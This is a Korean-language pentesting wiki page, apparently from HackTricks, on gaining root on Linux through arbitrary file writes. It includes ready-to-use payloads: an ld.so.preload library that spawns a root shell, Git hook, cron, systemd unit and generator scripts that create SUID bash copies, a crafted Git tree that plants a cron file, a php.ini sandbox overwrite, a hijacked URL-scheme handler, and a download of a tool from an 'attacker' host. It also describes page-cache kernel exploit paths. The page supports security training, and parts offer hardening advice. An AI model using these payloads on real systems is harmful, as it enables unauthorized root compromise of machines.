# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>임의 파일 쓰기를 통한 루트 권한 획득

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload`은 동적 링커가 다른 공유 객체보다 먼저 로드하는 공유 객체의 시스템 전체 목록입니다. 보안 실행 모드에서는 미리 로드에 추가 제한이 적용되므로, `/tmp/pe.so`와 같은 라이브러리 경로는 모든 SUID 바이너리에 적용되는 기법이 아닙니다.\
이 파일을 만들거나 수정할 수 있다면, 해당 파일을 로드하는 프로세스는 다른 공유 객체보다 먼저 목록에 있는 라이브러리를 로드하므로 그 프로세스의 권한으로 코드를 실행할 수 있습니다.<sup>[[12]](#references)</sup>

예를 들면 다음과 같습니다. `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>제약된 파일 쓰기로서의 OCR 출력

저장할 파일 이름을 호출자가 지정할 수 있는 OCR 서비스는 인식된 이미지 텍스트를 **제약된 파일 쓰기** 원시 기능으로 바꿀 수 있습니다. 저장되는 바이트는 이미지 바이트가 아니라 인식된 텍스트이므로 OCR 출력에 구문 오류가 없는지 확인하세요. 허용된 대상 경로에서 웹 실행이 가능하고 파일 이름에 `.php`를 사용할 수 있다면, 해당 텍스트는 요청될 때 실행될 수 있습니다. MakeSense에서는 로컬에서 접근 가능한 OCR 애플리케이션이 텍스트를 `/saved/` 아래에 저장했고, 루트 권한으로 실행되는 PHP 서버가 저장된 파일을 루트 권한으로 실행했습니다. 쓰기는 해당 디렉터리 안으로 제한되었으며, 경로 탐색이 가능하다는 점은 입증되지 않았습니다.<sup>[[37]](#references)</sup>

실행 시 획득하는 권한은 **PHP를 제공하는 프로세스**의 권한이지, 자동으로 OCR 작성자의 권한이 되는 것은 아닙니다. 대상의 실행 매핑과 런타임 ID를 확인하세요. 루트 권한의 OCR 작성자와 권한이 없는 웹 서버를 조합해도 PHP가 루트 권한으로 실행되는 것은 아닙니다.<sup>[[37]](#references)</sup> 직접적인 [웹 루트 업로드 패턴](../../pentesting-web/file-upload/)과 비교해 보세요.

### <span class="translation-source-anchor" id="git-hooks"></span>Git 훅

**Git 훅**은 커밋 및 병합 작업을 포함해 저장소에서 특정 이벤트가 발생했을 때 실행되는 스크립트입니다. **권한 있는 스크립트나 사용자**가 해당 작업을 수행하고 공격자가 **`.git` 폴더에 쓸 수 있다면**, 훅을 **권한 상승**에 사용할 수 있습니다.<sup>[[13]](#references)</sup>

예를 들어, 새 커밋이 생성될 때마다 실행되도록 Git 저장소의 **`.git/hooks`** 에 **스크립트를 생성**할 수 있습니다:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>권한 있는 Git 트리 내보내기의 경로 탐색

권한이 있는 동기화 도구는 체크아웃을 피하고, 대신 `git ls-tree`로 공격자가 영향을 줄 수 있는 저장소를 열거한 다음 `git cat-file`로 각 블롭을 읽고, 보고된 경로명을 스테이징 디렉터리에 결합한 뒤 직접 파일을 쓸 수 있습니다. 이때 `-c safe.directory=*`(소유자가 다른 저장소에 대한 Git의 보호 기능을 비활성화)를 사용하면서 대상 경로가 지정된 디렉터리 내부에 있는지 확인하지 않으면 **동기화 도구의 권한으로 임의 파일을 쓸 수 있게 됩니다** . 트리 항목의 이름이 절대 경로라면 Python의 `os.path.join(stage, name)`은 `stage`를 버립니다. 상대 경로 이름에 `../`가 포함되어 있으면 파일 시스템이 경로를 해석하는 과정에서 지정된 경로를 벗어납니다. 애플리케이션은 Git에 체크아웃을 요청하는 대신 원시 트리를 실제 파일로 만들기 때문에, 체크아웃 시점의 경로명 거부는 쓰기 대상 경로를 보호하지 못합니다.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

루트 권한으로 실행되는 서비스, 타이머, 배포 에이전트, 템플릿 가져오기 도구, 백업/복원 작업에서 다음과 같은 코드 형태를 찾아보세요:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

트리 항목은 다음과 같이 인코딩됩니다`<mode> SP <name> NUL <raw object ID>`. `git hash-object --literally` 옵션은 일반적인 파싱이나 `git fsck`에서 거부될 수 있는 객체 데이터를 의도적으로 허용하므로, 임시 클론에서 파일 이름이 절대 경로인 트리를 만들 수 있습니다. 이 예에서는 cron 파일 블롭을 만들고, 조작된 트리를 커밋으로 감싼 뒤 브랜치를 해당 커밋으로 이동합니다. 악용하려면 권한 있는 작업에서 사용하는 저장소를 업데이트할 권한과 잘못된 객체를 허용하는 Git 서버가 여전히 필요합니다.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

보안 강화는 저장소 수집과 최종 파일 시스템 작업을 모두 다뤄야 합니다.<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- `safe.directory=*` 대신 서비스가 신뢰해야 하는 정확한 저장소를 지정하고, 가능한 경우 저장소 처리를 root 권한 없이 실행하세요.
- 파일을 생성하기 전에 절대 경로 이름과 `.` 또는 `..` 구성 요소를 거부하세요. 경로를 결합한 뒤 정규화하고 대상이 지정된 루트 아래에 남아 있는지 확인하세요.
- 검사 후 파일을 여는 방식의 심볼릭 링크 경쟁 상태를 피하세요. 신뢰할 수 있는 디렉터리 파일 디스크립터를 기준으로 열고, Linux에서는 공격자가 제어하는 경로에 `openat2()`와 `RESOLVE_BENEATH`, `RESOLVE_NO_SYMLINKS`를 사용하세요.
- plumbing 출력에서 체크아웃을 다시 구현하기보다는 격리된 디렉터리에 일반 체크아웃을 수행하세요. 원시 객체 수집이 필요하다면 `receive.fsckObjects=true`와 같은 수신 측 검증을 활성화하고, 조작된 트리를 거부하는 데 필요한 경로명 관련 `receive.fsck.*` 검사 결과를 완화하지 마세요.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>권한 상승을 수반하는 구성 배포

일부 관리 서비스는 구성 파일에 의도된 시스템 상태를 저장한 뒤, 이를 권한을 높여 배포합니다. 예를 들어 [openmediavault는 `/etc/openmediavault/config.xml`에 구성을 저장하며](https://docs.openmediavault.org/en/7.x/faq.html), [RPC 인터페이스](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html)를 통해 서비스 변경 사항을 적용할 수 있습니다. 권한이 낮은 계정이 해당 파일을 쓰거나 교체할 수 있다면, 승인된 배포를 요청할 수도 있는지, 선택한 모듈이 변경된 필드를 root 권한으로 사용하는지도 확인하세요. SSH 계정 키, 예약 명령, 패키지 설치는 각각 전제 조건이 다릅니다. 파일이 존재하거나 XML 파일에 쓸 수 있다는 사실만으로는 어느 것도 입증되지 않습니다. 파일과 상위 디렉터리의 권한, 호출자의 그룹 및 RPC 권한 부여 상태, 설치된 버전, 실제 사용 주체를 확인하세요. 조사 중에는 구성을 수정하거나 적용 작업을 호출하지 마세요.

`/etc/fail2ban/action.d/` 아래의 Fail2Ban 동작 정의도 권한이 보호해야 하는 구성 경계입니다. 해당 디렉터리에 쓰기 및 탐색 권한이 있는 사용자는 동작 정의를 교체하거나 재정의 파일을 추가할 수 있지만, 디렉터리 권한만으로 코드 실행이 가능하다고 단정할 수는 없습니다. 활성화된 jail이 실제로 영향을 받는 동작을 선택하는지, Fail2Ban 서비스가 더 높은 권한으로 이를 실행하는지, 그리고 승인된 다시 로드/재시작과 일치하는 차단 이벤트가 발생할 예정인지 확인하세요. 관련 없는 Fail2Ban 재시작 sudo 권한은 정확한 서비스 호출에 적용되고 변경된 정의가 로드되는 경우에만 관련이 있습니다. [Fail2Ban의 동작 구성](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5)에는 동작 디렉터리와 jail의 관계가 설명되어 있습니다. 그 [샘플 동작](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf)은 차단이 발생하면 `actionban`이 서비스 사용자의 권한으로 실행된다는 점을 보여 줍니다. 조사 중에는 동작을 변경하거나 차단을 유발하지 말고 권한과 유효 구성을 확인하세요.

활성화된 Fail2Ban jail이 WHOIS 정보가 포함된 메일 동작을 사용할 때도 별도의 보안 경계가 생깁니다. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm)에서는 신뢰할 수 없는 WHOIS 텍스트가 GNU mailutils의 `mail`에 파이프로 전달되었으며, 이 프로그램의 이스케이프 처리를 통해 명령이 실행될 수 있었습니다. 권한이 낮은 파일 작성자는 **선택된 WHOIS 클라이언트**의 서버 재정의 구성을 변경할 수 있다면 응답에 영향을 줄 수 있습니다. [Debian의 `whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html)에는 그러한 파일의 예가 설명되어 있지만, 경로와 사용 방식은 설치 환경에 따라 다릅니다. 유효하게 적용되는 jail/action, 서비스 ID, 실제 WHOIS 클라이언트와 설정 경로, 메일 구현, 응답 제어, 설치된 공급업체 수정 사항 또는 백포트를 검토하세요. 쓰기 가능한 WHOIS 설정 파일, Fail2Ban 버전 또는 메일 action만으로는 이 공격 경로가 입증되지 않습니다. 수동 열거 중에는 외부 서버에 질의하거나 차단을 유발하지 마세요.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>TFTP 파일 생성 및 권한 있는 패키지 훅

접근 가능한 TFTP 서비스는 **실제로 적용되는** tftpd-hpa 설정이 root 권한으로 실행되고, 파일시스템 루트를 `--secure` 디렉터리로 노출하며, `--create`를 활성화한 경우 컨테이너 또는 로컬 사용자 경계를 넘을 수 있습니다. [tftpd-hpa 매뉴얼](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html)에는 파일 생성 및 사용자 옵션이 설명되어 있습니다. 이는 `/etc/apt/apt.conf.d/`를 비롯한 권한 있는 설정 디렉터리에 새 파일을 생성할 수 있는 후보 경로입니다. 기존 파일은 여전히 교체되지 않을 수 있습니다. [APT 설정 매뉴얼](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html)에는 `APT::Update::Pre-Invoke` 명령이 설명되어 있습니다. root 권한으로 실행되는 `apt update`가 더 높은 권한으로 동작하는 소비자가 될 수 있는 것은 새 설정 파일을 읽는 **경우에만**입니다. 실행 중인 데몬의 실제 인수와 ID, 네트워크 접근 가능 여부 및 필터링, 대상 디렉터리의 생성 정책, APT의 유효 설정 범위, 이후 권한 있는 명령의 실행을 확인하세요. 기본 파일, 쓰기 가능한 대상 디렉터리 또는 예약된 APT 명령만으로는 전체 경로가 입증되지 않습니다. 수동 분류에서는 파일 업로드나 APT 실행 없이 로컬 설정과 메타데이터를 제한된 범위에서 읽기만 해야 합니다.

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron 및 시간 관련 파일

root가 실행하는 cron 관련 파일에 **쓸 수 있다면**, 일반적으로 작업이 다음에 실행될 때 코드 실행을 얻을 수 있습니다. 살펴볼 만한 대상은 다음과 같습니다.<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- `/var/spool/cron/` 또는 `/var/spool/cron/crontabs/`에 있는 root의 crontab
- `systemd` 타이머와 해당 타이머가 실행하는 서비스

빠른 확인:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

일반적인 악용 경로:

- `/etc/crontab` 또는 `/etc/cron.d/`에 있는 파일에 **새 root cron 작업을 추가합니다**
- 이미 `run-parts`에서 실행하는 스크립트를 **교체합니다**
- 실행될 스크립트나 바이너리를 수정해 **기존 타이머 대상에 백도어를 심습니다**

최소 cron 페이로드 예시:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

`run-parts`에서 사용하는 cron 디렉터리 안에만 쓸 수 있다면, 대신 그곳에 실행 파일을 배치하세요:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts`는 대개 파일 이름에 점이 들어가면 무시하므로 `backup.sh`보다 `backup`과 같은 이름을 사용하는 것이 좋습니다.<sup>[[15]](#references)</sup>
- 일부 시스템은 기존 cron 대신 `systemd` 타이머를 사용하지만, 악용 방식은 같습니다. **나중에 root가 실행할 항목을 수정합니다**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>서비스 및 소켓 파일

**`systemd` 유닛 파일**이나 해당 파일에서 참조하는 파일을 작성할 수 있다면, 유닛을 다시 불러오고 재시작하거나 서비스/소켓 활성화 경로가 트리거될 때까지 기다려 루트 권한으로 코드를 실행할 수 있습니다.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

ACL을 포함해 시스템 유닛 디렉터리 자체에 대한 쓰기 및 검색 권한도 확인하세요. 디렉터리의 읽기/목록 조회가 거부되더라도 사용자가 `/etc/systemd/system`에 새 유닛을 만들 수 있습니다. 이 경로만으로는 아무것도 시작되지 않습니다. 시스템 관리자가 새 유닛을 불러오는지, 호출자에게 해당 이름의 유닛을 대상으로 루트 권한으로 실행할 수 있는 `systemctl start` 또는 `restart` 권한(또는 다른 권한 상승 활성화 경로)이 유효하게 부여되어 있는지, 그리고 서비스가 의도한 사용자 ID로 실행되는지 확인하세요. 디스크에서 변경된 기존 로드 유닛은 `daemon-reload`가 필요할 수 있습니다. 새 이름의 유닛은 불러오는 동작 방식이 다릅니다. 와일드카드 재시작 규칙만으로 충분하다고 판단하기 전에 sudo 인수와 제외 항목을 정확히 검토하세요. [systemd 유닛 검색 경로](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html)와 [systemctl의 불러오기 및 다시 불러오기 의미](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html)를 참조하세요.

눈여겨볼 대상은 다음과 같습니다.

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- 드롭인 재정의 파일 위치: `/etc/systemd/system/<unit>.d/*.conf`
- `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`에서 참조하는 서비스 스크립트/바이너리
- 루트 서비스가 불러오는 쓰기 가능한 `EnvironmentFile=` 경로

빠른 확인:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

흔한 악용 경로:

- 수정할 수 있는 루트 소유 서비스 유닛에서 **`ExecStart=` 덮어쓰기**
- 악성 `ExecStart=`를 포함한 **드롭인 재정의 추가** 및 기존 항목을 먼저 지우기
- 유닛이 이미 참조하는 스크립트/바이너리 **백도어 삽입**
- 소켓이 연결을 받으면 시작되는 해당 `.service` 파일을 수정해 **소켓 활성화 서비스 하이재킹**

악성 재정의 예:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

일반적인 활성화 흐름:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

서비스를 직접 재시작할 수 없더라도 소켓 활성화 유닛을 수정할 수 있다면, 백도어가 삽입된 서비스가 루트 권한으로 실행되도록 **클라이언트가 연결할 때까지 기다리기**만 하면 될 수도 있습니다.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>systemd 생성기 디렉터리

**시스템 생성기**는 시스템 관리자가 유닛 파일을 불러오기 전에 실행하는 실행 파일로, 부팅 중과 설정 다시 불러오기 중에 모두 실행됩니다. 따라서 시스템 생성기 디렉터리(또는 기존 실행 파일 생성기)에 대한 쓰기 권한은 직접적인 루트 코드 실행 수단입니다. 감사를 수행할 때 `*.service` 및 `*.timer` 파일만 확인하면 이 취약점을 놓치기 쉽습니다.<sup>[[35]](#references)[[36]](#references)</sup>

일반적인 검색 순서는 `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/`, `/usr/lib/systemd/system-generators/`입니다(일부 배포판은 `/lib/systemd/system-generators/`를 `/usr` 병합을 통해 노출합니다). 앞쪽 디렉터리에 같은 이름의 실행 파일이 있으면 뒤쪽 디렉터리의 파일을 가립니다. 이 **입력 실행 파일 디렉터리**를 생성기가 만든 임시 유닛 출력이 들어 있는 `/run/systemd/generator`, `/run/systemd/generator.early`, `/run/systemd/generator.late`와 혼동하지 마세요.<sup>[[35]](#references)</sup>

빠른 확인:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

새로 만든 생성기에는 실행 비트를 설정해야 합니다. 쓰기 기능으로 바이트는 제어할 수 있지만 모드는 제어할 수 없다면, 이미 실행 가능한 생성기를 대상으로 삼으세요. 일반적으로 제자리에서 파일을 잘라도 메타데이터는 유지됩니다. 디렉터리 자체에 쓸 수 있다면 새 항목을 만들고 실행 가능하도록 설정하세요.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

**시스템** 관리자를 대상으로 `systemctl daemon-reload`를 실행하려면 적절한 권한이 필요하지만, 이 명령은 모든 시스템 생성기를 다시 실행합니다. 그렇지 않다면 권한 있는 사용자의 다시 로드, 패키지 작업 또는 재부팅을 기다리세요. `~/.config/systemd/user-generators/`와 같은 사용자 생성기 디렉터리는 사용자 관리자 권한으로 실행되며, 그 자체로는 루트 권한을 **제공하지 않습니다** .<sup>[[35]](#references)</sup>

보안 강화 및 위협 탐지를 위해 마지막 모드 비트만이 아니라 모든 경로 구성 요소와 ACL을 확인하고, 생성기의 해시 및 패키지 소유권을 기준선으로 삼으세요. 또한 모든 시스템 생성기 입력 디렉터리에서 생성, 이름 변경, 내용 변경 또는 권한 변경을 감지하도록 경고를 설정하세요. 일회성 생성기는 실행 후 스스로 삭제할 수 있고, `/run/systemd/generator*` 아래의 생성된 유닛 트리는 다음 다시 로드 때 재구성되므로 쓰기 작업을 모니터링하는 것이 중요합니다.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>권한이 있는 PHP 샌드박스에서 사용하는 제한적인 `php.ini` 덮어쓰기

일부 사용자 지정 데몬은 사용자 제공 PHP를 검증할 때 **제한된 `php.ini`** (예: `disable_functions=exec,system,...`)를 사용해 `php`를 실행합니다. 샌드박스 코드에 **쓰기 기능이 하나라도** (예: `file_put_contents`) 남아 있고 데몬이 사용하는 **정확한 `php.ini` 경로**에 접근할 수 있다면, 제한을 해제하도록 **해당 설정을 덮어쓴** 다음, 상승된 권한으로 실행되는 두 번째 페이로드를 제출할 수 있습니다.<sup>[[2]](#references)</sup>

일반적인 흐름:

1. 첫 번째 페이로드가 샌드박스 설정을 덮어씁니다.
2. 위험한 함수가 다시 활성화되었으므로 두 번째 페이로드가 코드를 실행합니다.

간단한 예시(데몬이 사용하는 경로로 바꾸세요):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

데몬이 루트로 실행되거나 루트 소유 경로를 사용해 검증한다면, 두 번째 실행은 루트 권한 컨텍스트를 얻게 됩니다. 샌드박스 런타임에서 여전히 파일을 쓸 수 있을 때 이는 본질적으로 **설정 덮어쓰기를 통한 권한 상승**입니다.

### binfmt_misc

`binfmt_misc`는 `/proc/sys/fs/binfmt_misc` 아래에 등록 항목을 노출합니다. 각 등록 항목은 파일 유형 패턴을 인터프리터와 연결합니다. 권한에 미치는 영향은 누가 등록 항목을 변경할 수 있는지, 그리고 이후 어떤 프로세스가 패턴에 일치하는 파일을 실행하는지에 따라 달라집니다. 따라서 이를 권한 상승 경로로 간주하기 전에 해당 조건을 확인하세요.<sup>[[21]](#references)</sup>

`CAP_DAC_OVERRIDE`가 있는 실행 파일 헬퍼가 호출자 제어 데이터를 받아 `/proc/sys/fs/binfmt_misc/register`에 기록한다면, 호출자가 해당 노드에 직접 쓸 수 없더라도 별도의 등록 경로가 될 수 있습니다. 열거 중에는 헬퍼를 실행하지 말고 입력 처리 및 쓰기 동작을 검토하세요. 등록 규칙에 `C` 플래그가 있으면 인터프리터는 일치한 바이너리를 기준으로 한 자격 증명을 받습니다. 따라서 루트 소유의 SUID 대상과 일치하면 호출자가 제어하는 인터프리터가 루트로 실행될 수 있습니다. `binfmt_misc` 마운트 및 등록 정책, 헬퍼의 유효 기능, 정확한 규칙과 인터프리터 경로, 실행 가능한 SUID 대상, 그리고 `no_new_privs` 또는 `nosuid` 마운트가 SUID 권한 전환을 억제하는지 확인하세요. 기능 비트나 내장된 경로 문자열만으로는 검토 단서에 불과합니다.<sup>[[21]](#references)</sup> SUID 억제 조건은 [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html)를 참조하세요.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>스키마 핸들러 덮어쓰기(http: 또는 https: 등)

데스크톱 환경은 MIME 연결 및 데스크톱 항목을 사용해 URI 스킴을 처리할 애플리케이션을 선택합니다. 관련 사용자별 설정 및 데스크톱 항목 디렉터리에 쓸 수 있는 공격자는 해당 스킴이 자신이 제어하는 실행 프로그램을 가리키도록 바꿀 수 있습니다. `$HOME/.config/mimeapps.list` 파일을 수정해 HTTP 및 HTTPS URL 핸들러가 악성 파일을 가리키도록 하면(예: `x-scheme-handler/http=evil.desktop` 및 `x-scheme-handler/https=evil.desktop`), 사용자가 클릭할 때 해당 데스크톱 항목이 실행될 수 있습니다.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>루트가 사용자가 쓸 수 있는 스크립트/바이너리를 실행하는 경우

권한이 높은 작업 흐름에서 `/bin/sh /home/username/.../script`와 같은 명령(또는 권한이 없는 사용자가 소유한 디렉터리 안의 바이너리)을 실행한다면 이를 탈취할 수 있습니다:<sup>[[1]](#references)</sup>

- **실행 감지:** pspy로 프로세스를 모니터링해 루트가 사용자가 제어하는 경로를 호출하는지 포착합니다.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **쓰기 가능 여부 확인:** 대상 파일과 해당 디렉터리 모두 사용자가 소유하거나 쓸 수 있는지 확인합니다.
- **대상 탈취:** 원본 바이너리/스크립트를 백업하고 SUID 셸을 생성하는 페이로드(또는 다른 루트 권한 동작)를 넣은 다음 권한을 복원합니다:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **권한 있는 동작을 트리거합니다** (예: 헬퍼를 실행하는 UI 버튼 누르기). 루트가 탈취한 경로를 다시 실행하면 `./rootshell -p`로 권한이 상승된 셸을 확보합니다.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>권한 있는 바이너리를 페이지 캐시에서만 수정하기

일부 커널 버그는 파일을 **디스크상에서** 수정하지 않습니다. 대신 읽을 수 있는 파일의 **페이지 캐시 사본**만 수정할 수 있게 합니다. **setuid** 바이너리나 그 밖에 **루트가 실행하는** 바이너리를 대상으로 삼을 수 있다면, 다음 실행 때 메모리에서 공격자가 제어하는 바이트가 실행되어 권한이 상승할 수 있습니다. 디스크상의 파일 해시는 바뀌지 않습니다.<sup>[[3]](#references)[[4]](#references)</sup>

이는 **런타임에만 적용되는 파일 쓰기 프리미티브**로 생각하면 유용합니다:<sup>[[3]](#references)</sup>

- **디스크는 깨끗한 상태 유지**: inode와 디스크상의 바이트는 바뀌지 않음
- **메모리는 오염됨**: 캐시된 페이지를 읽거나 실행하는 프로세스는 공격자가 수정한 콘텐츠를 가져옴
- **효과는 일시적**: 재부팅하거나 캐시가 퇴출되면 변경 사항이 사라짐

이 프리미티브는 기존의 **임의 파일 쓰기**와 Dirty COW / Dirty Pipe 같은 과거의 **페이지 캐시 악용** 버그 사이에 있습니다:<sup>[[3]](#references)</sup>

- Dirty COW는 경쟁 상태에 의존했습니다
- Dirty Pipe에는 쓰기 위치 제약이 있었습니다
- 취약한 경로에서 파일에 연결된 캐시 페이지에 직접 쓸 수 있다면 페이지 캐시 전용 프리미티브가 더 안정적일 수 있습니다

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>일반적인 권한 상승 흐름

1. **파일에 연결된 페이지 캐시 페이지**에 쓸 수 있는 커널 프리미티브를 확보합니다
2. **읽을 수 있는 권한 상승 바이너리** 또는 루트 권한으로 실행되는 다른 파일에 적용합니다
3. 페이지가 캐시에서 제거되기 **전에** 실행을 트리거합니다
4. 디스크의 파일은 수정되지 않은 것처럼 보이는 동안 루트 권한으로 코드를 실행합니다

일반적으로 가치가 높은 대상:

- **setuid-root** 바이너리
- **루트 서비스**가 실행하는 헬퍼
- **호스트 커널/페이지 캐시를 공유하는 컨테이너**에서 흔히 실행되는 바이너리

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>AF_ALG + `splice()` 예시 경로

Copy Fail(CVE-2026-31431)은 이 유형의 좋은 예입니다. 취약한 경로는 Linux 암호화 사용자 공간 API(`AF_ALG` / `algif_aead`)에 있었습니다.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()`는 읽을 수 있는 파일의 페이지 캐시 페이지 참조를 암호화 TX 산개 목록으로 옮길 수 있습니다
- 인플레이스 `algif_aead` 복호화 경로는 소스 버퍼와 대상 버퍼를 재사용했습니다
- 그런 다음 `authencesn`이 대상 태그 영역에 기록했습니다
- 해당 영역이 여전히 splice된 파일 기반 페이지를 참조하고 있으면, 기록 내용은 **대상 파일의 페이지 캐시**에 쓰였습니다

따라서 중요한 기법은 CVE 자체가 아니라 다음과 같은 패턴입니다:

- **파일 기반 캐시 페이지를 커널 하위 시스템에 전달합니다**
- 하위 시스템이 **이를 쓰기 가능한 출력으로 처리**하게 합니다
- 메모리에서 작고 제어된 덮어쓰기를 트리거합니다

공개 PoC는 반복적인 **4바이트 쓰기**로 메모리의 `/usr/bin/su`를 패치한 다음 실행했습니다.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>ESP / XFRM + netfilter TEE 복제 예시 경로

DirtyClone(CVE-2026-43503)은 같은 **페이지 캐시에만 쓰고 루트 권한을 얻는** 패턴의 또 다른 변형을 보여 줍니다. 다만 이번에는 `AF_ALG`가 아니라 **IPsec ESP 복호화**가 쓰기 대상입니다.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

중요한 기법은 **메타데이터 세탁 단계**입니다:

- `splice()`는 **읽기 전용 파일 기반 페이지 캐시 페이지**를 ESP-in-UDP 패킷에 넣습니다
- 원래 DirtyFrag 완화책은 해당 skb에 `SKBFL_SHARED_FRAG`를 표시하여 `esp_input()`이 **복호화 전에 복사**하도록 했습니다
- netfilter `TEE`는 `nf_dup_ipv4()` -> `__pskb_copy_fclone()`를 통해 패킷을 복제합니다
- 클론은 **동일한 물리적 페이지 캐시 참조**를 유지하지만 `SKBFL_SHARED_FRAG`는 잃습니다
- 그러면 `esp_input()`은 클론을 안전한 것으로 간주하고 파일이 매핑된 페이지에서 **`cbc(aes)`를 제자리에서 복호화**합니다

